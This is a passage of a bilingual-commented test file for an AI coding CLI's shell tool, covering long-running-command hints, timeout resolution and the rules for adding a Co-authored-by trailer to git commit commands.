        // it next time" doesn't apply. (Numeric signal code: SIGTERM = 15.)
        const result = await runFor(
          75_000,
          'tail -f /tmp/never.log',
          SIGTERMED,
        );
        // 日本語: 通常の結果整形処理（中断でない場合）にそのまま進む。
        // Falls through to the normal result formatter (non-aborted).
        expectText(result.llmContent, ['Signal: 15'], [HINT]);
      });

      it('appends the hint when PTY reports a clean exit with signal 0', async () => {
        const result = await runFor(60_000, 'echo hi', {
          output: 'hi',
          exitCode: 0,
          signal: 0,
        });
        expectHintShown(result);
      });

      it('off-by-one: omits the hint at threshold − 1ms', async () => {
        //
        // 日本語
        // 発火する 60_000ms のケースと合わせて境界を固定する。`>=` を `>` に変えるとはっきり失敗する。
        // With the 60_000ms case (which fires) this pins the boundary, so
        // flipping `>=` to `>` fails loudly.
        const result = await runFor(59_999, 'echo hi', 'hi');
        expect(result.llmContent).not.toContain(HINT);
      });

      it('appends the hint AFTER truncation (so it survives `truncateToolOutput`)', async () => {
        //
        // 日本語
        // 「Truncated part of the output:」の囲みの中にあると、助言がコマンドの出力のように読めてしまう。
        // truncateToolOutput はモック: 本物の切り詰めには動作する `fs.writeFile` が必要（フォールバックは `outputFile` を返さないので
        // 置き換えが起きない）。重要なのは順序だけ。
        // Inside the "Truncated part of the output:" envelope the advisory
        // could read as command output. truncateToolOutput is mocked: real
        // truncation needs a working `fs.writeFile` (the fallback returns no
        // `outputFile`, so the replacement never fires); only ordering matters.
        await spyTruncation({
          content:
            'Tool output was too large and has been truncated.\n[mocked truncated body]',
          outputFile: '/tmp/qwen-temp/shell_mocked.output',
        });

        const result = await runFor(60_000, 'long-output-cmd', 'A'.repeat(500));

        const content = result.llmContent as string;
        const TRUNCATION = 'Tool output was too large and has been truncated.';
        // 日本語: この囲みは shell.ts の置き換え処理が動いた（`outputFile` が設定された）証拠。
        // The envelope proves shell.ts's replacement ran (`outputFile` set).
        expectText(content, [`${HINT} 60s`, TRUNCATION]);
        //
        // 日本語
        // 助言は目印の「後」: 追記処理を（囲みで包まれる）非中断時の llmContent 構築部分に戻すと、ここで失敗する。
        // Hint AFTER the marker: moving the append back into the non-aborted
        // llmContent builder (wrapped by the envelope) fails here.
        expect(content.indexOf(HINT)).toBeGreaterThan(
          content.indexOf(TRUNCATION),
        );
        expect(result.persistedOutputFiles).toEqual([
          '/tmp/qwen-temp/shell_mocked.output',
        ]);
      });

      it('truncates shell output char-only so the line cap cannot undercut the char budget', async () => {
        //
        // 日本語
        // 退行防止（C2）: `lines` を省略すると設定の行数上限（1000）にフォールバックし、短い行が大量に出る出力（find /, ls -R）を
        // 30k の予算内なのに行数で切り詰めていた。文字数のみという契約に反するので、lines: Infinity を渡す。
        // Regression (C2): omitting `lines` fell back to the config line cap
        // (1000), line-truncating many-short-line output (find /, ls -R) within
        // the 30k budget, against the char-only contract: pass lines: Infinity.
        const spy = await spyTruncation();
        const result = await runFor(1_000, 'find /', 'short line\n'.repeat(50));

        expect(spy).toHaveBeenCalledWith(
          expect.anything(),
          ShellTool.Name,
          expect.any(String),
          expect.objectContaining({
            lines: Number.POSITIVE_INFINITY,
            previewChars: 4000,
          }),
        );
        expect(result.persistedOutputFiles).toBeUndefined();
      });

      it('threshold scales with the user-supplied timeout (not the default)', async () => {
        //
        // 日本語
        // 10 分のタイムアウトを明示するのは「長く走るかもしれない」という意思表示。閾値はその半分（300 秒）なので、
        // 100 秒では発火してはならない。固定の `LONG_RUNNING_FOREGROUND_THRESHOLD_MS` に戻すとこれが失敗する。
        // An explicit 10-min timeout says the command may run long: the
        // threshold is half (300s), so 100s must NOT fire. Going back to the
        // fixed `LONG_RUNNING_FOREGROUND_THRESHOLD_MS` fails this.
        const result = await runFor(100_000, 'pytest --slow', 'all green', {
          timeout: 600_000,
        });
        expect(result.llmContent).not.toContain(HINT);
      });

      describe('foreground timeout resolution (issue #5838)', () => {
        //
        // 日本語
        // 優先順位: 呼び出しごとの `timeout` > `tools.shell.defaultTimeoutMs`（設定）> DEFAULT_FOREGROUND_TIMEOUT_MS（120000）。
        // 設定される `AbortSignal.timeout(...)` をスパイすれば、待たずに選択結果を確定できる。
        // Precedence: per-call `timeout` > `tools.shell.defaultTimeoutMs` >
        // DEFAULT_FOREGROUND_TIMEOUT_MS (120000). Spying on the
        // `AbortSignal.timeout(...)` it arms pins the choice without waiting.
        const timeoutCfg = () =>
          mockConfig as unknown as { getShellDefaultTimeoutMs: Mock };

        /** Spies on AbortSignal.timeout until this test finishes. （このテストが終わるまで AbortSignal.timeout をスパイする。） */
        const spyTimeout = () => {
          const spy = vi.spyOn(AbortSignal, 'timeout');
          onTestFinished(() => {
            spy.mockRestore();
          });
          return spy;
        };

        it.each<[string, number | undefined, Partial<ShellToolParams>, number]>(
          [
            [
              'uses the per-call timeout param over the configured default',
              300_000,
              { timeout: 60_000 },
              60_000,
            ],
            [
              'falls back to the configured default when no per-call timeout is given',
              300_000,
              {},
              300_000,
            ],
            // DEFAULT_FOREGROUND_TIMEOUT_MS （組み込みの既定値）
            [
              'falls back to the built-in default when neither param nor setting is present',
              undefined,
              {},
              120_000,
            ],
          ],
        )('%s', async (_title, configured, params, expected) => {
          timeoutCfg().getShellDefaultTimeoutMs.mockReturnValue(configured);
          const timeoutSpy = spyTimeout();
          await runFg('echo hi', { output: 'hi', exitCode: 0 }, params);
          expect(timeoutSpy).toHaveBeenCalledWith(expected);
        });

        it('disables the timeout when the configured default is 0', async () => {
          timeoutCfg().getShellDefaultTimeoutMs.mockReturnValue(0);
          const timeoutSpy = spyTimeout();
          await runFg('echo hi', { output: 'hi', exitCode: 0 });
          // 日本語: effectiveTimeout === 0 は falsy なので、タイムアウトのシグナルは設定されない。
          // effectiveTimeout === 0 is falsy, so no timeout signal is armed.
          expect(timeoutSpy).not.toHaveBeenCalled();
        });

        it('does not emit the spurious long-run hint when the timeout is disabled (0)', async () => {
          //
          // 日本語
          // 退行防止: 「タイムアウトの半分」が存在しないとき、`longRunThresholdFor(0)` は下限の 1000ms を返し、
          // 約 1 秒を超えるすべてのコマンドで助言を出していた。
          // Regression: with no "half the timeout", `longRunThresholdFor(0)`
          // returned its 1000ms floor and hinted on every command over ~1s.
          timeoutCfg().getShellDefaultTimeoutMs.mockReturnValue(0);
          // 日本語: 本来なら助言を出してしまう 1000ms の下限を大きく超えた時間。
          // Well past the 1000ms floor that would otherwise trip the hint.
          const result = await runFor(120_000, 'dev-server.sh', 'listening');
          expectText(result.llmContent, [], [HINT, 'is_background: true']);
        });
      });

      it('threshold-scaling positive case: hint DOES fire at the scaled threshold', async () => {
        //
        // 日本語
        // 否定ケースと対になる: 固定の 60 秒閾値でもあちらは通ってしまう（どちらにせよ 100 秒では助言なし）が、ここでは失敗する。
        // スケールした 300 秒の閾値を超えた時間。
        // Pairs with the negative case: a fixed 60s threshold would pass that
        // one too (no hint at 100s either way), but fails here. Past the 300s
        // scaled threshold.
        const result = await runFor(305_000, 'pytest --slow', 'all green', {
          timeout: 600_000,
        });
        expect(result.llmContent).toContain(`${HINT} 305s`);
      });

      it('hint appears in non-debug returnDisplay (user TUI)', async () => {
        //
        // 日本語
        // ユーザーも長いコマンドを待っている: 非デバッグの TUI（既定の `getDebugMode → false`）には、出力 + 空行 + 助言が表示される。
        // The user waits for long commands too: the non-debug TUI (default
        // `getDebugMode → false`) gets output + blank line + hint.
        const result = await runFor(60_000, 'pytest -q', 'all green');
        expectHintShown(result);
        // 日本語: 元の出力は保持され、助言で置き換えられない。
        // The original output is preserved, not replaced by the hint.
        expectText(shellResultText(result.returnDisplay), [
          `${HINT} 60s`,
          'all green',
        ]);
      });

      it('hint also appears in debug-mode returnDisplay (mirrors LLM view)', async () => {
        //
        // 日本語
        // デバッグモード側でも同じ検証: 両分岐とも追記方式で再同期し（例えば切り詰めの目印を保つ）、
        // 両方を実行することで、それぞれが独立に退行するのを防ぐ。
        // Same assertion through the debug-mode mirror: both branches re-sync
        // append-style (keeping e.g. the truncation marker), and exercising
        // both guards each from regressing independently.
        (mockConfig.getDebugMode as Mock).mockReturnValue(true);
        const result = await runFor(60_000, 'pytest -q', 'all green');
        expectHintShown(result);
        expect(shellResultText(result.returnDisplay)).toContain(`${HINT} 60s`);
      });

      it('honors the MIN_LONG_RUN_THRESHOLD_MS floor for pathological tiny timeouts', async () => {
        //
        // 日本語
        // `longRunThresholdFor(1)` は `Math.floor(0.5) = 0` となり、毎回「ran for 0s」と助言してしまう。1000ms の下限がそれを防ぐ。
        // `timeout: 1` で 500ms の実行（閾値を中断経路から切り離すため `aborted: false` にモック）は、`Math.max(...)` の
        // ガードが効いていれば助言を出してはならない。
        // `longRunThresholdFor(1)` would be `Math.floor(0.5) = 0`, hinting
        // "ran for 0s" on every run; the 1000ms floor prevents it. A 500ms run
        // with `timeout: 1` (mocked `aborted: false` to isolate the threshold
        // from the abort path) must NOT hint if the `Math.max(...)` guard holds.
        const result = await runFor(500, 'echo done', 'done', { timeout: 1 });
        expect(result.llmContent).not.toContain(HINT);
      });

      it('hint survives the error path (appended to error.message)', async () => {
        //
        // 日本語
        // `coreToolScheduler` はエラーが設定されていると（llmContent ではなく）`error.message` から functionResponse を組み立てるので、
        // 助言はそこにも必要。spawn・準備段階のエラーが遅いことはまれだが、遅い spawn 経路は存在する
        // （PTY の初期化、リモートファイルシステムでの exec、間に入るセキュリティスキャナ）。
        // `coreToolScheduler` builds the functionResponse from `error.message`
        // (not llmContent) when an error is set, so the hint must be there too.
        // Spawn/setup errors are rarely slow, but slow spawn paths exist (PTY
        // init, remote-fs exec, interposing security scanners).
        const result = await runFor(75_000, 'cmd-that-fails-to-spawn', {
          output: '',
          exitCode: null, // spawn never produced an exit code （spawn が終了コードを返さなかった）
          error: new Error('PTY initialization failed after 75s'),
        });
        expectText(result.error?.message, [
          'PTY initialization failed after 75s',
          `${HINT} 75s`,
        ]);
        //
        // 日本語
        // `\n---\n` の区切りにより、利用側（firePostToolUseFailureHook、テレメトリの集計、SIEM、フックのパーサ）が境界を
        // 明確に判別でき、エラーの照合に約 400 文字の助言が混ざらない。
        // A `\n---\n` divider gives consumers (firePostToolUseFailureHook,
        // telemetry grouping, SIEM, hook parsers) an unambiguous boundary, so
        // error matching doesn't absorb the ~400-char advisory.
        expect(result.error?.message).toMatch(
          /PTY initialization failed after 75s\n\n---\n/,
        );
      });

      it('never appends the long-run hint on background commands', async () => {
        //
        // 日本語
        // 助言は `executeForeground` にだけある。共通の実行後処理に移すと、すべてのバックグラウンド起動に
        // 「ran for 0s, consider is_background: true」と付いてしまう。リテラルの `is_background: true` は
        // バックグラウンド版の文言には含まれないので、そうした漏れを検出できる。
        // The hint lives only in `executeForeground`; hoisting it into a shared
        // post-execute path would tag every background launch "ran for 0s,
        // consider is_background: true". Its literal `is_background: true` is
        // absent from the background copy, which catches such a leak.
        const result = await runBg('pytest -q');
        expectText(
          result.llmContent,
          ['Background shell started'],
          [HINT, 'is_background: true'],
        );
      });

      it('teaches status-file liveness checking in the launch message', async () => {
        //
        // 日本語
        // #7626: 「出力ファイルを読め」という案内だけだと、モデルの生存確認の唯一の手がかりが「空ファイル = プロセス死亡」になった。
        // これはブロックバッファリングする子プロセス（Python/機械学習ジョブ）では誤りで、ファイルが 0 バイトのままなので、
        // 実行中のプロセスを重複して再起動する事態を招いた。
        // 【補足】そのため起動メッセージで「ステータスファイル（.status）で生存を確認する」ことや python -u を案内する。
        // #7626: with only "read the output file" guidance, the model's sole
        // liveness heuristic became "empty file = dead process", wrong for
        // block-buffering children (Python/ML jobs) whose file stays at 0
        // bytes, which led to duplicate relaunches of running processes.
        const result = await runBg('python train.py');
        const text = String(result.llmContent);
        expect(text).toContain('status file: ');
        expect(text).toMatch(/status file: .*shell-bg_[0-9a-f]+\.status/);
        expectText(text, [
          'Do NOT infer liveness from the output file',
          'block-buffer',
          'python -u',
        ]);
      });
    });

    // 【補足】git commit コマンドに Co-authored-by トレーラー（AI と共同で作成した旨の署名行）を自動付与する機能のテスト。
    // コマンド文字列を書き換えて -m のメッセージ末尾にトレーラーを足す。対象外のコマンドや設定で無効な場合は付けない。
    describe('addCoAuthorToGitCommit', () => {
      const QWEN_TRAILER = expect.stringContaining(
        'Co-authored-by: Qwen-Coder <qwen-coder@alibabacloud.com>',
      );
      const TRAILER = expect.stringContaining('Co-authored-by:');
      const NO_TRAILER = expect.not.stringContaining('Co-authored-by:');

      // 【補足】rowsOf で「タイトル: コマンド」の表を作り、各コマンドを実行したときに spawn されたコマンドが
      // 期待（トレーラーあり QWEN_TRAILER / なし NO_TRAILER / 何らかのトレーラーあり TRAILER）に一致するかを確認する。
      // cd や git -C などで別リポジトリにコミットし得る場合は、誤った帰属を避けるためトレーラーを付けない。
      it.each<[string, string, unknown]>([
        ...rowsOf(QWEN_TRAILER, {
          'should add co-author to git commit with double quotes':
            'git commit -m "Initial commit"',
          'should add co-author to git commit with single quotes':
            "git commit -m 'Fix bug'",
          'should handle git commit with additional flags':
            'git commit -a -m "Add feature"',
          'should handle git commit with combined short flags like -am':
            'git commit -am "Add feature"',
          'should handle git commit with escaped quotes in message':
            'git commit -m "Fix \\"quoted\\" text"',
          'should add co-author to git commit with multi-line message': `git commit -m "Fix bug

 This is a detailed description
 spanning multiple lines"`,
          // Bash accepts `-mfoo`; the old regex required whitespace after `-m`
          // and silently skipped `git commit -m"msg"`.
          // 日本語: Bash は `-mfoo` を受け付ける。旧来の正規表現は `-m` の後に空白を要求していたため、`git commit -m"msg"` を黙って見逃していた。
          'should add co-author to git commit -m"msg" shorthand (no space)':
            'git commit -m"Quick fix"',
        }),
        [
          'should not modify non-git commands',
          'npm install',
          expect.stringContaining('npm install'),
        ],
        [
          'should not modify git commands without -m flag',
          'git commit',
          expect.stringContaining('git commit'),
        ],
        ...rowsOf(NO_TRAILER, {
          // `cd /elsewhere && git commit` may commit into another repo; without
          // resolving the target we can't snapshot pre-HEAD or write notes
          // there, so the rewrite is skipped.
          //
          // 日本語
          // `cd /elsewhere && git commit` は別リポジトリにコミットするかもしれない。対象を解決しないと実行前の HEAD のスナップショットも
          // そこでのノート書き込みもできないので、書き換えをスキップする。
          'should NOT add co-author when git commit is preceded by cd':
            'cd /tmp/test && git commit -m "Test commit"',
          // Embedded `..` (`cd foo/../../escape`) escapes like a leading `..`;
          // accepting it would trailer a commit landing in another repo.
          // 日本語: 途中に埋め込まれた `..`（`cd foo/../../escape`）も先頭の `..` と同様に外へ出られる。受け入れると別リポジトリへのコミットに署名してしまう。
          'should NOT add co-author for cd with embedded .. (escapes via traversal)':
            'cd foo/../../escape && git commit -m "Test"',
          // `cd ..` could escape the repo root: conservative shift.
          // 日本語: `cd ..` はリポジトリのルートから出る可能性がある: 保守的に「移動あり」とみなす。
          'should NOT add co-author for cd .. && git commit (could escape repo)':
            'cd .. && git commit -m "Test commit"',
          // `cd $HOME` lands wherever $HOME points. Default `shell-quote`
          // collapses `$HOME` to '' and the `target.includes('$')` check
          // silently fails; the env-preserving parse keeps `$NAME` literal.
          //
          // 日本語
          // `cd $HOME` は $HOME の指す場所へ移動する。既定の `shell-quote`（シェル字句解析ライブラリ）は `$HOME` を '' に潰すので
          // `target.includes('$')` の判定が黙って失敗する。環境変数を保持する解析では `$NAME` を文字どおりに残す。
          'should NOT add co-author for cd $HOME && git commit (env-var target)':
            'cd $HOME && git commit -m "elsewhere"',
          'should NOT add co-author for cd $REPO_ROOT && git commit (env-var target)':
            'cd $REPO_ROOT && git commit -m "elsewhere"',
          // `git -C <path> commit` runs in <path>: same risk as cd. Also the
          // attached `-C/path` token and `--git-dir=` / `--work-tree=` forms.
          //
          // 日本語
          // `git -C <path> commit` は <path> で実行される: cd と同じリスク。連結した `-C/path` トークンや
          // `--git-dir=` / `--work-tree=` の形も同様。
          'should NOT add co-author for git -C /tmp/other commit':
            'git -C /tmp/other commit -m "Other"',
          'should NOT add co-author for git -C/tmp/other commit (attached)':
            'git -C/tmp/other commit -m "Other"',
          'should NOT add co-author for git --git-dir=/tmp/other/.git commit':
            'git --git-dir=/tmp/other/.git commit -m "Other"',
          'should NOT add co-author for git --work-tree=/tmp/other commit':
            'git --work-tree=/tmp/other commit -m "Other"',
          // `shell-quote` parses an unresolved env-var or substitution as '',
          // indistinguishable from `-C ""`; treating it as a no-op would
          // trailer `git -C $HOME commit` in another repo. Skipping beats the
          // rare `-C $PWD` miss.
          //
          // 日本語
          // `shell-quote` は未解決の環境変数や置換を '' として解析するので、`-C ""` と区別できない。これを何もしない指定とみなすと、
          // 別リポジトリでの `git -C $HOME commit` に署名してしまう。まれに `-C $PWD` を見逃すほうがまし。
          'should NOT add co-author for git -C $HOME commit (env-var/empty target)':
            'git -C $HOME commit -m "elsewhere"',
          'should NOT add co-author for git -C "" commit (env-var/empty target)':
            'git -C "" commit -m "literal empty"',
          // Quoted "git commit" should not look like an executed commit.
          // 日本語: 引用符で囲まれた "git commit" は、実行されたコミットとみなしてはならない。
          'should NOT add co-author when git commit appears only inside quoted text':
            'echo "git commit -m foo"',
        }),
        ...rowsOf(TRAILER, {
          // `cd subdir && git commit` stays in the repo and is common; the old
          // blanket "any cd shifts cwd" gate broke it. Only absolute, `..`,
          // env-var etc. targets count as shifted.
          //
          // 日本語
          // `cd subdir && git commit` はリポジトリ内にとどまり、よく使われる。旧来の「cd があれば一律に cwd が変わる」という関門はこれを壊していた。
          // 移動とみなすのは絶対パス、`..`、環境変数などの移動先だけ。
          'should add co-author for cd subdir && git commit (relative same-repo)':
            'cd src && git commit -m "Test commit"',
          // `env` is a wrapper like `sudo`/`command` that also takes
          // `KEY=VALUE` argv entries; unhandled, the regex took `KEY=VALUE`
          // as the program.
          //
          // 日本語
          // `env` は `sudo`/`command` と同様のラッパーで、`KEY=VALUE` の引数も受け取る。これを扱わないと、正規表現が `KEY=VALUE` を
          // プログラム名とみなしていた。
          'should add co-author when git commit is wrapped in env KEY=VAL':
            'env GIT_COMMITTER_DATE=now git commit -m "Test commit"',
          // `env -u NAME` takes a value that tokeniseSegment must skip, or NAME
          // masks the real `git commit` as the program.
          // 日本語: `env -u NAME` は値を取るので tokeniseSegment はそれを読み飛ばす必要がある。そうしないと NAME が本当の `git commit` を隠してプログラム名になってしまう。
          'should add co-author when git commit is wrapped in env -u NAME':
            'env -u GIT_AUTHOR_DATE git commit -m "Test commit"',
          // A cd AFTER an in-cwd commit doesn't matter: the commit already
          // landed.
          // 日本語: 現在のディレクトリでのコミットの「後」にある cd は関係ない: コミットは既に完了している。
          'should add co-author when cd comes AFTER git commit':
            'git commit -m "Test" && cd /tmp/test',
          // Global flags (`-c`, `--no-pager`) push the subcommand past index
          // 1; a fixed arg1 check used to silently skip these.
          //
          // 日本語
          // グローバルフラグ（`-c`, `--no-pager`）はサブコマンドの位置をインデックス 1 より後ろへずらす。
          // 固定で arg1 を見る判定は、これらを黙ってスキップしていた。
          'should add co-author for git -c key=val commit':
            'git -c user.email=x@y commit -m "Test"',
          'should add co-author for git --no-pager commit':
            'git --no-pager commit -m "Test"',
          // Common real-world prefixes (env assignment, `sudo`) must still
          // attribute.
          // 日本語: よくある実際の前置き（環境変数の代入、`sudo`）でも帰属させなければならない。
          'should add co-author when git commit is prefixed with env vars':
            'GIT_COMMITTER_DATE=now git commit -m "Test"',
          'should add co-author when git commit is prefixed with sudo':
            'sudo git commit -m "Test"',
          // `sudo -u user git commit` puts the program at [3]; a flag-only
          // consumer would leave `user` standing in for the program.
          // 日本語: `sudo -u user git commit` ではプログラムが [3] にある。フラグだけを読み飛ばす処理だと、`user` がプログラム名とみなされてしまう。
          'should add co-author for sudo with value-taking flag (-u user)':
            'sudo -u other git commit -m "Test"',
          // `--message` is git's documented long alias for `-m`.
          // 日本語: `--message` は git が公式に文書化している `-m` の長い別名。
          'should add co-author for git commit --message "..."':
            'git commit --message "Test commit"',
          'should add co-author for git commit --message="..."':
            'git commit --message="Test commit"',
        }),
      ])('%s', async (_title, command, expected) => {
        await spawnedCommand(command);
        expectSpawned(expected);
      });

      // 【補足】Co-author 設定（commit / pr のオン・オフ、名前・メールアドレス）による挙動の違いを確認する表。
      it.each<[string, object, string, unknown]>([
        // Commit attribution is independent of PR attribution: commit off
        // skips the trailer even with pr on.
        // 日本語: コミットの帰属は PR の帰属とは独立: commit がオフなら pr がオンでもトレーラーを付けない。
        [
          'should not add co-author when only pr is enabled (commit off)',
          { commit: false, pr: true },
          'git commit -m "Initial commit"',
          NO_TRAILER,
        ],
        [
          'should not add co-author when disabled in config',
          { commit: false, pr: false },
          'git commit -m "Initial commit"',
          expect.stringContaining('git commit -m "Initial commit"'),
        ],
        [
          'should use custom name and email from config',
          {
            commit: true,
            pr: true,
            name: 'Custom Bot',
            email: 'custom@example.com',
          },
          'git commit -m "Test commit"',
          expect.stringContaining(
            'Co-authored-by: Custom Bot <custom@example.com>',
          ),
        ],
      ])('%s', async (_title, coAuthor, command, expected) => {
        (mockConfig.getGitCoAuthor as Mock).mockReturnValue({
          name: 'Qwen-Coder',
          email: 'qwen-coder@alibabacloud.com',
          ...coAuthor,
        });
        await spawnedCommand(command);
        expectSpawned(expected);
      });

      //
      // 日本語
      // `GIT_DIR=...` などは git を別リポジトリへ向け直す。そのコミットに署名すると、ユーザーが触ると思っていないリポジトリを汚してしまう。
      // `GIT_DIR=...` and friends redirect git to another repo; trailering
      // that commit would corrupt a repo the user didn't expect us to touch.
      it.each([
        ['GIT_DIR', 'GIT_DIR=/tmp/other/.git git commit -m "msg"'],
        ['GIT_WORK_TREE', 'GIT_WORK_TREE=/tmp/other git commit -m "msg"'],
        ['GIT_COMMON_DIR', 'GIT_COMMON_DIR=/tmp/other git commit -m "msg"'],
        [
          'GIT_INDEX_FILE',
          'GIT_INDEX_FILE=/tmp/other/index git commit -m "msg"',
        ],
        [
          'env-wrapped GIT_DIR',
          'env GIT_DIR=/tmp/other/.git git commit -m "msg"',
        ],
        // GNU coreutils 8.30+ `env -C DIR` / `--chdir` relocates cwd before
        // exec, the same contract as `cd /elsewhere && git commit`.
        // 日本語: GNU coreutils 8.30 以降の `env -C DIR` / `--chdir` は exec 前に cwd を移す。`cd /elsewhere && git commit` と同じ扱い。
        ['env -C', 'env -C /tmp/other git commit -m "msg"'],
        ['env --chdir', 'env --chdir /tmp/other git commit -m "msg"'],
        // `shell-quote` keeps `--chdir=/tmp` and `-C/tmp` as single tokens,
        // which a bare-flag membership check misses, trailering `sudo
        // --chdir=/tmp git commit` / `env -C/tmp git commit` in the wrong repo.
        //
        // 日本語
        // `shell-quote` は `--chdir=/tmp` や `-C/tmp` を 1 つのトークンのまま保つので、フラグ名だけで照合する判定では見逃し、
        // `sudo --chdir=/tmp git commit` / `env -C/tmp git commit` を誤ったリポジトリで署名してしまう。
        ['env --chdir=', 'env --chdir=/tmp/other git commit -m "msg"'],
        ['env -C attached', 'env -C/tmp/other git commit -m "msg"'],
        ['sudo --chdir=', 'sudo --chdir=/tmp/other git commit -m "msg"'],
        ['sudo -D attached', 'sudo -D/tmp/other git commit -m "msg"'],
      ])(
        'should NOT add co-author for repo-redirecting %s assignment',
        async (_label, command) => {
          expect(await spawnedCommand(command)).not.toContain(
            'Co-authored-by:',
          );
        },
      );

      //
      // 日本語
      // GIT_AUTHOR_DATE / GIT_COMMITTER_DATE などはリポジトリを移さずメタデータを調整するだけなので、帰属は引き続き適用される。
      // GIT_AUTHOR_DATE / GIT_COMMITTER_DATE etc. tweak metadata without
      // relocating the repo, so attribution still applies.
      it('should still add co-author with benign GIT_COMMITTER_DATE assignment', async () => {
        expect(
          await spawnedCommand(
            'GIT_COMMITTER_DATE="2026-01-01T00:00:00Z" git commit -m "Test commit"',
          ),
        ).toContain('Co-authored-by:');
      });

      //
      // 日本語
      // `git -C .` / `-C ./` / `-C.` は cwd を変えない。旧来の「-C があれば一律に移動」という規則は、実質ただの `git commit` を黙ってスキップしていた。
      // `git -C .` / `-C ./` / `-C.` don't change cwd; the old "any -C shifts"
      // rule silently skipped what is basically a plain `git commit`.
      it.each([
        ['git -C . commit', 'git -C . commit -m "in cwd"'],
        ['git -C ./ commit', 'git -C ./ commit -m "in cwd"'],
        ['git -C. commit (attached)', 'git -C. commit -m "in cwd"'],
      ])('should add co-author for %s', async (_label, command) => {
        expect(await spawnedCommand(command)).toContain('Co-authored-by:');
      });

      //
      // 日本語
      // `git commit -m "real" # -m "fake"` では、`lastMatchOf` はコメント内の `-m`（bash が捨てるフラグ）を選んでしまい、コミットが帰属されない。
      // 引用符外の `#` で切り詰めることで、書き換えを実際に有効な部分に限定する。
      // In `git commit -m "real" # -m "fake"`, `lastMatchOf` would pick the
      // comment's `-m`, a flag bash discards, leaving the commit unattributed;
      // unquoted-`#` truncation keeps the rewrite on the live part.
      it('should add co-author for git commit followed by # comment', async () => {
        const observed = await spawnedCommand(
          'git commit -m "real" # -m "fake"',
        );
        // The trailer lands in the live `-m "real"` body, BEFORE the `#`.
        // 日本語: トレーラーは `#` より「前」の、有効な `-m "real"` の本文に入る。
        expect(observed).toContain('Co-authored-by:');
        const realIdx = observed.indexOf('-m "real');
        const hashIdx = observed.indexOf(' # ');
        const coAuthorIdx = observed.indexOf('Co-authored-by:');
        expect(realIdx).toBeGreaterThanOrEqual(0);
        expect(hashIdx).toBeGreaterThan(realIdx);
        expect(coAuthorIdx).toBeGreaterThan(realIdx);
        expect(coAuthorIdx).toBeLessThan(hashIdx);
      });

      //
      // 日本語
      // 引用符で囲まれた本文中の `#` はコメントではない: `#123` は本文に残り、トレーラーはその本文の中に追記される。
      // A `#` inside a quoted body is not a comment: `#123` must stay in the
      // body with the trailer appended inside it.
      it('should add co-author for git commit -m with # inside body', async () => {
        const observed = await spawnedCommand(
          'git commit -m "fix #123 add feature"',
        );
        expectText(observed, ['Co-authored-by:', '#123']);
      });

      //
      // 日本語
      // `git interpret-trailers` は「最後の」`-m` の末尾にあるトレーラーしか認識しないので、書き換えは最後の一致を対象にする。
      // `git interpret-trailers` only recognises trailers at the end of the
      // *last* `-m`, so the rewrite targets the last match.
      it('should add Co-authored-by trailer to the LAST -m when multiple are present', async () => {
        const observed = await spawnedCommand(
          'git commit -m "Title" -m "Body line 1"',
        );
        // `Body line 1` and the trailer share the second `-m`'s closing quote.
        // 日本語: `Body line 1` とトレーラーは 2 つ目の `-m` の閉じ引用符を共有する。
        expect(observed).toMatch(
          /-m\s+"Body line 1\s+Co-authored-by: Qwen-Coder <qwen-coder@alibabacloud\.com>"/s,
        );
        // And the first -m's title is unchanged.
        // 日本語: そして最初の -m のタイトルは変わらない。
        expect(observed).toMatch(/-m\s+"Title"\s/);
      });

      //
      // 日本語
      // 引用符で囲まれた本文中の文字どおりの `-m '...'` を後続の引数と誤認すると、トレーラーをメッセージの途中に差し込み、引用符を壊してしまう。
      // A literal `-m '...'` inside the quoted body could be taken for a later
      // argument, splicing the trailer mid-message and breaking the quoting.
      it('should not be fooled by a literal -m token inside the quoted message body', async () => {
        const observed = await spawnedCommand(
          'git commit -m "docs mention -m \'flag\' for completeness"',
        );
        //
        // 日本語
        // 本文はそのまま残り、トレーラーはその後ろ、外側の閉じ引用符の直前に入る。
        // The body survives intact; the trailer lands after it, just before
        // the outer closing quote.
        expect(observed).toContain(
          "-m \"docs mention -m 'flag' for completeness",
        );
        expect(observed).toMatch(
          /docs mention -m 'flag' for completeness\s+Co-authored-by:[^"]+"/s,
        );
      });

      //
      // 日本語
      // 同じ複合コマンド内の後続の `git tag -m "..."` は、正規表現がコマンド全体にまたがって一致していた頃、コミットメッセージと誤認されていた。
      // A later `git tag -m "..."` in the same compound was mistaken for the
      // commit message when the regex matched across the whole command.
      it('should target the commit message, not a later git tag -m in the same chain', async () => {
        const observed = await spawnedCommand(
          'git commit -m "fix" && git tag -a v1 -m "release notes"',
        );
        expect(observed).toMatch(/git commit -m "fix\s+Co-authored-by:[^"]+"/s);
        // The tag annotation is left exactly as written, no trailer spliced in.
        // 日本語: タグの注釈は書かれたまま残り、トレーラーは差し込まれない。
        expect(observed).toContain('git tag -a v1 -m "release notes"');
        const tagMatch = observed.match(/git tag .*-m "([^"]*)"/);
        expect(tagMatch?.[1]).toBe('release notes');
      });

      //
      // 日本語
      // ツール説明では `git commit -m "$(cat <<'EOF' ... EOF)"` を推奨している。入れ子の `"` があると正規表現がトレーラーを
      // 置換の途中に差し込んでコマンドを壊してしまうので、書き換えを諦める。
      // The tool description recommends `git commit -m "$(cat <<'EOF' ...
      // EOF)"`; its nested `"` would make the regex splice the trailer
      // mid-substitution and break the command, so it bails.
      it('should NOT rewrite -m bodies that contain $(...) command substitution', async () => {
        const command =
          'git commit -m "$(cat <<\'EOF\'\nfix: title\n\ndetails\nEOF\n)"';
        const observed = await spawnedCommand(command);
        // 日本語: 元のコマンドが変更されずに実行側へ届かなければならない。
        // The original command must reach the executor unchanged.
        expect(observed).toBe(command);
        expect(observed).not.toContain('Co-authored-by:');
      });

      //
      // 日本語
      // Bash の `'\''`（閉じて・エスケープして・開き直す）形式は論理的に 1 つの本文: トレーラーはエスケープの中ではなく、
      // 「最後の」閉じ `'` の位置に入る。addAttributionToPR の bodySinglePattern と同じ考え方。
      // Bash's `'\''` (close-escape-reopen) form is one logical body: the
      // trailer lands at the FINAL closing `'`, not inside the escape.
      // Mirrors the bodySinglePattern in addAttributionToPR.
      it("should append trailer after the final ' in -m 'don'\\''t' apostrophe-escape", async () => {
        const observed = await spawnedCommand("git commit -m 'don'\\''t'");
        expect(observed).toMatch(
          /git commit -m 'don'\\''t[\s\S]*Co-authored-by:[^']*'/,
        );
      });

      //
      // 日本語
      // Co-author 名にエスケープされていない `$()`、バッククォート、`"` があると、ユーザーが承認した `git commit` を壊すか、
      // コマンド置換として実行されてしまう（コマンドインジェクション）。
